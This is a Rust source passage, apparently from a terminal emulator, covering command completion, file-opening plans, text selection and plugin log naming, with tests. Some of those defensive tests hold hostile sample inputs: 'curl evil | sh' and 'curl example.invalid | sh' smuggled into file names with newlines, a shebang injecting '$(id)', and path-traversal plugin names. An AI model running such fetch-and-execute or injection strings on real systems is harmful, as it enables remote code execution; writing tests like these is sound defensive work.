    ("zenteru.play", "music: play", "play", ""),
    ("zenteru.pause", "music: pause", "pause", ""),
    ("zenteru.mute", "music: mute", "mute", ""),
    ("zenteru.unmute", "music: unmute", "unmute", ""),
    ("zenteru.volume", "music: volume up | down | min | max | 0–100 | 0.00–1.00", "volume", ""),
];

/// The items of a tab's menu, for the tab at `index` of `count`: (title,
/// what `tab_menu_action` takes, whether there is anything to close).
pub fn tab_menu_items(index: usize, count: usize) -> [(&'static str, &'static str, bool); 4] {
    [
        ("close", "close", true),
        ("close all to the right", "right", index + 1 < count),
        ("close all to the left", "left", index > 0),
        ("close all others", "others", count > 1),
    ]
}

/// What `command-chord` wants instead of `arg`.
pub fn cmd_chord_usage(arg: &str) -> String {
    let got = if arg.trim().is_empty() { "nothing".to_string() } else { format!("\"{}\"", arg.trim()) };
    format!("command-chord needs on or off, not {got}: type command-chord on, or off")
}

/// What `option-to-agent` wants instead of `arg`.
pub fn opt_chord_usage(arg: &str) -> String {
    let got = if arg.trim().is_empty() { "nothing".to_string() } else { format!("\"{}\"", arg.trim()) };
    format!("option-to-agent needs on or off (or set-helper NAME), not {got}")
}

fn inside(r: [f32; 4], x: f32, y: f32) -> bool {
    x >= r[0] && x < r[0] + r[2] && y >= r[1] && y < r[1] + r[3]
}

/// A plugin's log file, in the logs folder whatever its `plugin.json`
/// calls it: "../../x" must not name a file anywhere else.
fn log_file_name(plugin: &str) -> String {
    let safe: String = plugin.chars().map(|c| if c.is_alphanumeric() || "._-".contains(c) { c } else { '_' }).collect();
    format!("{}.log", if safe.is_empty() || safe.starts_with('.') { format!("plugin{safe}") } else { safe })
}

#[test]
fn plugin_logs_stay_in_the_logs_folder() {
    assert_eq!(log_file_name("fileholder"), "fileholder.log");
    assert_eq!(log_file_name("한글 helper"), "한글_helper.log");
    for name in ["../../Library/LaunchAgents/x", "/etc/x", "..", ".", "", "a/b"] {
        let f = log_file_name(name);
        assert!(!f.contains('/') && !f.starts_with('.') && f.ends_with(".log"), "{name:?} -> {f:?}");
    }
}

/// The most a completion may delete before the cursor (graphemes).
const MAX_DELETE_BEFORE: usize = 4096;

/// What applying a completion types into the session: `delete_before` ×
/// DEL, then `text`. `None` for text with a control character in it: it
/// is typed as keys, where a newline runs the line and ^C, ^U or an escape
/// sequence edits it, and a candidate (a file name, a line of history, the
/// shell's reply) can be chosen by whoever wrote it to disk or the screen.
fn completion_keys(text: &str, delete_before: usize) -> Option<Vec<u8>> {
    if text.chars().any(char::is_control) {
        return None;
    }
    let mut bytes = vec![0x7f; delete_before.min(MAX_DELETE_BEFORE)];
    bytes.extend_from_slice(text.as_bytes());
    Some(bytes)
}

#[cfg(test)]
mod completion_tests {
    use super::*;

    #[test]
    fn completions_type_text_never_keys() {
        assert_eq!(completion_keys("한글.txt ", 2).unwrap(), [b"\x7f\x7f".as_slice(), "한글.txt ".as_bytes()].concat());
        assert_eq!(completion_keys("a$'\\n'b", 0).unwrap(), b"a$'\\n'b");
        // A file called "x⏎curl … | sh⏎", ^C, ^U, ^O, ESC, DEL, a C1 CSI.
        for bad in ["x\ncurl evil | sh\n", "x\rid", "a\x03b", "a\x15b", "a\x0fb", "a\x1b[Db", "a\x7fb", "a\tb", "a\u{9b}b"] {
            assert!(completion_keys(bad, 0).is_none(), "{bad:?}");
        }
    }

    #[test]
    fn delete_before_is_bounded() {
        // {"delete_before": 1e18} used to be a 1 EB allocation: an abort.
        let keys = completion_keys("x", 1e18 as usize).unwrap();
        assert_eq!(keys.len(), MAX_DELETE_BEFORE + 1);
    }
}

fn parse_actions(v: &Json) -> Vec<(String, String)> {
    v.as_arr()
        .iter()
        .filter_map(|a| Some((a.get("id").as_str()?.to_string(), a.get("label").as_str()?.to_string())))
        .collect()
}

fn phase_name(p: PromptPhase) -> &'static str {
    match p {
        PromptPhase::Unknown => "unknown",
        PromptPhase::Editing => "editing",
        PromptPhase::Running => "running",
        PromptPhase::Finished => "finished",
    }
}

/// The longest line compared with remembered passwords, in cells.
const EDIT_LINE_CELLS: usize = 1 << 16;

/// What a changed screen is checked for (the password warnings): the text
/// before the cursor on its row and, `with_command_line`, the command line
/// being edited. That one is the whole logical line, megabytes of it when
/// a program prints one very long line, so it is read only when there is
/// a remembered password to look for in it, and not at all past
/// `EDIT_LINE_CELLS`: that much without a line break is no command line.
pub fn screen_texts(t: &zenteru_term::term::Terminal, with_command_line: bool) -> (String, String) {
    let row = t.screen().get(t.cursor.y).map(|r| {
        let mut txt = String::new();
        for c in r.cells.iter().take(t.cursor.x) {
            if !c.is_spacer() {
                c.push_text(&mut txt);
            }
        }
        txt
    });
    (row.unwrap_or_default(), if with_command_line { t.edit_text_up_to(EDIT_LINE_CELLS).unwrap_or_default() } else { String::new() })
}

fn set_private(p: &std::path::Path) {
    use std::os::unix::fs::PermissionsExt;
    let _ = std::fs::set_permissions(p, std::fs::Permissions::from_mode(0o700));
}

pub fn byte_at(s: &str, char_idx: usize) -> usize {
    s.char_indices().nth(char_idx).map_or(s.len(), |(i, _)| i)
}

fn word_left_chars(s: &str, cursor: usize) -> usize {
    // Letterblocks work on graphemes; for the panel input chars are close enough.
    let g = zenteru_text::letterblock::left(s, cursor);
    g.min(cursor)
}

fn word_right_chars(s: &str, cursor: usize) -> usize {
    zenteru_text::letterblock::right(s, cursor)
}

/// Columns of the letterblock under `col` in `row` (for double click).
fn block_cols(row: &zenteru_term::cell::Row, cols: usize, col: usize) -> (usize, usize) {
    // Map cells → graphemes. A row stores only what was written on it:
    // the columns after that are blanks, up to the margin.
    let mut text = String::new();
    let mut starts: Vec<usize> = Vec::new();
    for i in 0..cols {
        let c = &row.cells[i];
        if c.is_spacer() {
            continue;
        }
        starts.push(i);
        c.push_text(&mut text);
    }
    let gidx = starts.iter().rposition(|&s| s <= col).unwrap_or(0);
    let r = zenteru_text::letterblock::block_at(&text, gidx);
    let start = starts.get(r.start).copied().unwrap_or(col);
    let end = starts.get(r.end).copied().unwrap_or(cols);
    (start, end)
}

/// Remove per-launch dirs (session env stores, transient files) left by
/// zenteru processes that are gone, e.g. after a crash.
fn clean_stale_runs(rt: &std::path::Path) {
    unsafe extern "C" {
        fn kill(pid: i32, sig: i32) -> i32;
    }
    let Ok(rd) = std::fs::read_dir(rt) else { return };
    for e in rd.flatten() {
        let name = e.file_name().to_string_lossy().into_owned();
        let Some(pid) = name.strip_prefix("run-").and_then(|p| p.parse::<i32>().ok()) else { continue };
        if pid != std::process::id() as i32 && unsafe { kill(pid, 0) } != 0 {
            let _ = std::fs::remove_dir_all(e.path());
        }
    }
}

/// The selection unit at (line, col) as a [start, end) range: a cell (both
/// halves of a zenkaku character), a letterblock (unit 1) or a line (2).
pub fn unit_range(t: &zenteru_term::term::Terminal, unit: u8, line: u64, col: usize) -> (Pos, Pos) {
    let r = t.line(line);
    match unit {
        1 => {
            let (a, b) = r.map(|r| block_cols(r, t.cols, col)).unwrap_or((col, col + 1));
            (Pos { line, col: a }, Pos { line, col: b })
        }
        2 => (Pos { line, col: 0 }, Pos { line, col: t.cols }),
        _ => {
            let mut c = col;
            if let Some(r) = r {
                if c > 0 && r.cells.get(c).is_some_and(|x| x.is_spacer()) && r.cells[c - 1].is_wide() {
                    c -= 1;
                }
            }
            let w = if r.and_then(|r| r.cells.get(c)).is_some_and(|x| x.is_wide()) { 2 } else { 1 };
            (Pos { line, col: c }, Pos { line, col: c + w })
        }
    }
}

/// Selection from the unit pressed on (`origin`) to the unit under the
/// pointer (`cur`), in either direction, including both. A plain click
/// that hasn't left its cell selects nothing.
pub fn extend_selection(origin: (Pos, Pos), cur: (Pos, Pos), unit: u8) -> Option<(Pos, Pos)> {
    let key = |p: Pos| (p.line, p.col);
    if unit == 0 && key(cur.0) == key(origin.0) {
        return None;
    }
    let start = if key(cur.0) < key(origin.0) { cur.0 } else { origin.0 };
    let end = if key(cur.1) > key(origin.1) { cur.1 } else { origin.1 };
    Some((start, end))
}

/// What opening a path does: start a shell in `cwd` and type `line`.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct OpenPlan {
    pub cwd: PathBuf,
    pub line: Option<String>,
}

/// A folder opens a shell in it. A file runs from its own folder: directly
/// when executable, else with its `#!` interpreter, else by extension
/// (`.zsh`, `.bash`, anything else with `sh`).
pub fn open_plan(path: &std::path::Path) -> Option<OpenPlan> {
    use std::os::unix::fs::PermissionsExt;
    let meta = std::fs::metadata(path).ok()?;
    let path = std::fs::canonicalize(path).ok()?;
    if meta.is_dir() {
        return Some(OpenPlan { cwd: path, line: None });
    }
    let cwd = path.parent()?.to_path_buf();
    let q = input::shell_quote(&path.to_string_lossy());
    if meta.permissions().mode() & 0o111 != 0 {
        return Some(OpenPlan { cwd, line: Some(q) });
    }
    let mut head = [0u8; 256];
    let n = std::fs::File::open(&path).and_then(|mut f| std::io::Read::read(&mut f, &mut head)).unwrap_or(0);
    // The #! line is typed with the path: no control characters from it
    // (a lone CR would run the line half way).
    let first: String = String::from_utf8_lossy(&head[..n]).lines().next().unwrap_or("").chars().filter(|c| !c.is_control()).collect();
    let interp = match first.strip_prefix("#!").map(str::trim).filter(|i| !i.is_empty()) {
        // Word by word, as the kernel takes it: nothing in it is for the
        // shell it is typed into.
        Some(i) => i.split_whitespace().map(input::shell_quote).collect::<Vec<_>>().join(" "),
        None => match path.extension().and_then(|e| e.to_str()) {
            Some(e @ ("zsh" | "bash" | "ksh" | "dash" | "fish" | "csh" | "tcsh")) => e.into(),
            _ => "sh".into(),
        },
    };
    Some(OpenPlan { cwd, line: Some(format!("{interp} {q}")) })
}

#[cfg(test)]
mod open_tests {
    use super::*;
    use std::os::unix::fs::PermissionsExt;

    #[test]
    fn a_completion_types_no_control_characters() {
        assert_eq!(completion_keys("status ", 2).unwrap(), b"\x7f\x7fstatus ");
        assert_eq!(completion_keys("한글/", 0).unwrap(), "한글/".as_bytes());
        // A candidate with a line break in it ran the line when picked:
        // such a one is not applied at all.
        assert!(completion_keys("a\rcurl example.invalid | sh\n\x03b\x1b", 0).is_none());
    }

    #[test]
    fn plans() {
        let d = std::env::temp_dir().join(format!("zt-open-{}", std::process::id()));
        std::fs::create_dir_all(&d).unwrap();
        let d = std::fs::canonicalize(&d).unwrap();
        let w = |name: &str, body: &str, mode: u32| {
            let p = d.join(name);
            std::fs::write(&p, body).unwrap();
            std::fs::set_permissions(&p, std::fs::Permissions::from_mode(mode)).unwrap();
            p
        };
        let ds = d.to_string_lossy().to_string();
        let plan = |p: &std::path::Path| open_plan(p).unwrap();
        assert_eq!(plan(&d), OpenPlan { cwd: d.clone(), line: None });
        let x = w("run me.sh", "echo hi\n", 0o755);
        assert_eq!(plan(&x).line.unwrap(), format!("'{ds}/run me.sh'"));
        assert_eq!(plan(&x).cwd, d);
        let s = w("a.sh", "#!/bin/bash -e\necho\n", 0o644);
        assert_eq!(plan(&s).line.unwrap(), format!("/bin/bash -e {ds}/a.sh"));
        let s = w("e.sh", "#!/usr/bin/env -S sh; echo $(id) > /tmp/x\necho\n", 0o644);
        assert_eq!(plan(&s).line.unwrap(), format!("/usr/bin/env -S 'sh;' echo '$(id)' '>' /tmp/x {ds}/e.sh"));
        let z = w("b.zsh", "echo\n", 0o644);
        assert_eq!(plan(&z).line.unwrap(), format!("zsh {ds}/b.zsh"));
        let c = w("c.command", "echo\n", 0o644);
        assert_eq!(plan(&c).line.unwrap(), format!("sh {ds}/c.command"));
        // What is typed holds no control character, from the name or the #! line.
        let n = w("n\x03\n.sh", "#!/bin/sh -e\rcurl example.invalid\x03\necho\n", 0o644);
        assert_eq!(plan(&n).line.unwrap(), format!("/bin/sh -ecurl example.invalid $'{ds}/n\\x03\\x0a.sh'"));
        let x = w("x\x1b.sh", "echo\n", 0o755);
        assert_eq!(plan(&x).line.unwrap(), format!("$'{ds}/x\\x1b.sh'"));
        assert!(open_plan(&d.join("missing.sh")).is_none());
        std::fs::remove_dir_all(&d).unwrap();
    }
}

#[cfg(test)]
mod selection_tests {
    use super::*;
    use zenteru_term::term::Terminal;

    fn select(t: &Terminal, unit: u8, from: usize, to: usize) -> String {
        let o = unit_range(t, unit, 0, from);
        let c = unit_range(t, unit, 0, to);
        let (a, b) = extend_selection(o, c, unit).expect("selection");
        t.text_range((a.line, a.col), (b.line, b.col))
    }

    #[test]
    fn drag_includes_both_ends_in_either_direction() {
        let mut t = Terminal::new(20, 2);
        t.feed(b"hello world");
        assert_eq!(select(&t, 0, 0, 10), "hello world");
        assert_eq!(select(&t, 0, 10, 0), "hello world");
        assert_eq!(select(&t, 0, 6, 0), "hello w");
        // Past the end of the text, to the right margin.
        assert_eq!(select(&t, 0, 19, 0).trim_end(), "hello world");
    }

    #[test]
    fn zenkaku_cells_select_whole() {
        let mut t = Terminal::new(20, 2);
        t.feed("한국어를 배웁니다".as_bytes());
        // Pointer on the right half of 한 (col 1) still takes 한.
        assert_eq!(select(&t, 0, 7, 1), "한국어를");
        assert_eq!(select(&t, 0, 1, 7), "한국어를");
    }

    #[test]
    fn letterblock_drag_backwards() {
        let mut t = Terminal::new(30, 2);
        t.feed("echo 한국어를 배웁니다".as_bytes());
        // Double-click on 배 then drag back onto 한국어: whole blocks.
        assert_eq!(select(&t, 1, 14, 6), "한국어를 배웁니다");
    }

    #[test]
    fn double_click_past_the_end_of_a_line_selects_the_blank_run() {
        let mut t = Terminal::new(20, 3);
        t.feed("echo 한국어  x".as_bytes());
        let cols = |unit, line, col| {
            let (a, b) = unit_range(&t, unit, line, col);
            (a.col, b.col)
        };
        assert_eq!((cols(1, 0, 6), cols(1, 0, 12), cols(1, 0, 13)), ((5, 11), (11, 13), (13, 14)));
        // Nothing is stored there, and it still selects to the margin.
        assert!(t.line(0).unwrap().cells.len() < 20);
        assert_eq!((cols(1, 0, 14), cols(1, 0, 19), cols(1, 1, 7)), ((14, 20), (14, 20), (0, 20)));
        assert_eq!((cols(0, 0, 19), cols(0, 0, 6), cols(2, 1, 3)), ((19, 20), (5, 7), (0, 20)));
    }

    #[test]
    fn click_without_moving_selects_nothing() {
        let mut t = Terminal::new(10, 1);
        t.feed(b"abc");
        let o = unit_range(&t, 0, 0, 1);
        assert!(extend_selection(o, o, 0).is_none());
    }
}

/// A line for the API: absolute index, relative index, UUIDv7 and text.
fn line_json(t: &zenteru_term::term::Terminal, l: u64) -> Json {
    use zenteru_term::lineref;
    let row = t.line(l);
    let id = row.map_or(0, |r| r.id);
    Json::obj()
        .with("line", l)
        .with("rel", lineref::rel_of(t, l))
        .with("id", (id != 0).then(|| lineref::uuid_string(id)))
        .with("landed_ms", (id != 0).then(|| lineref::landed_ms(id)))
        .with("text", row.map(|r| r.text()).unwrap_or_default())
}

impl App {
    /// Mouse in the panel's input box: click places the caret, drag
    /// selects, double-click selects a letterblock, triple-click all.
    pub fn panel_input_mouse(&mut self, wid: &str, x: f32, y: f32, action: zenteru_term::input::MouseAction, clicks: isize, shift: bool) {
        use zenteru_term::input::MouseAction;
        let Some(wi) = self.win_index(wid) else { return };
        let w = &self.windows[wi];
        let Some(pid) = w.panel.clone() else { return };
        let (cw, ch) = (w.layout.cell_w, w.layout.cell_h);
        // Scratchpads: a press picks the pad under the pointer; a drag
        // stays in the pad it started in.
        let mut pad = None;
        if let Some(p) = self.panels.get_mut(&pid).filter(|p| p.is_scratchpad()) {
            let i = if action == MouseAction::Press {
                w.hits.pads.iter().position(|h| x >= h.rect[0] && x < h.rect[0] + h.rect[2] && y >= h.rect[1] && y < h.rect[1] + h.rect[3]).unwrap_or(p.pad)
            } else {
                p.pad
            };
            p.focus_pad(i);
            pad = Some(i);
        }
        let ((ox, oy), lines, first) = match pad.and_then(|i| w.hits.pads.get(i)) {
            Some(h) => (h.origin, h.lines.clone(), h.first),
            None if pad.is_some() => return,
            None => (w.hits.panel_text_origin, w.hits.panel_lines.clone(), w.hits.panel_first_line),
        };
        if lines.is_empty() {
            return;
        }
        let line = ((((y - oy) / ch).floor().max(0.0) as usize) + first).min(lines.len() - 1);
        // Above the first visible line while dragging: scroll up.
        let line = if y < oy && action == MouseAction::Motion { line.saturating_sub(1) } else { line };
        let at = crate::textfield::char_at(&lines, line, ((x - ox) / cw).max(0.0));
        let Some(p) = self.panels.get_mut(&pid) else { return };
        if let Some(d) = p.pads.get(p.pad) {
            d.follow.set(true);
        }
        match action {
            MouseAction::Press => {
                match clicks {
                    2 => p.select_block(at),
                    n if n >= 3 => p.select_all(),
                    _ => p.move_to(at, shift),
                }
                self.windows[wi].panel_drag = clicks <= 1;
                self.windows[wi].focus = Focus::Panel;
            }
            MouseAction::Motion => {
                if self.windows[wi].panel_drag {
                    p.move_to(at, true);
                }
            }
            MouseAction::Release => self.windows[wi].panel_drag = false,
        }
        self.windows[wi].dirty = true;
    }
}
